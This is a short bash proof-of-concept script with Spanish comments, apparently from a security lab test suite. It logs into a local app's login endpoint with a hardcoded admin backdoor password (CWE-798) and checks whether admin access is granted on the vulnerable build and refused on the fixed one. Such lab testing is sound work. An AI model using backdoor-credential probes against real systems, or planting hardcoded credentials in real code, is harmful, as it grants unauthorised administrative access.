#!/usr/bin/env bash
# V10 - Credencial hardcodeada (CWE-798). Backdoor de admin en el fuente.
POC_ID=V10; source "$(dirname "$0")/lib.sh"
RESP="$(curl -s -X POST "$BASE/api/auth/login" -H 'Content-Type: application/json' \
  -d '{"email":"intruso@lab.local","password":"Adm1n-Lab-2026!"}')"
record "POST /api/auth/login con la contrasena hardcodeada" "$RESP"
LEGIT="$(login_token "$BASE" dana@lab.local dana-password-123)"
if [ "$TARGET" = vulnerable ]; then
  echo "$RESP" | grep -q '"role":"admin"' && pass "admin obtenido con la credencial hardcodeada" || fail "la credencial no funciono"
else
  echo "$RESP" | grep -q '"role":"admin"' && fail "la credencial hardcodeada aun funciona"
  echo "$RESP" | grep -q "invalidas" && [ -n "$LEGIT" ] && pass "backdoor desactivado y login legitimo OK" || fail "fallo el login legitimo"
fi
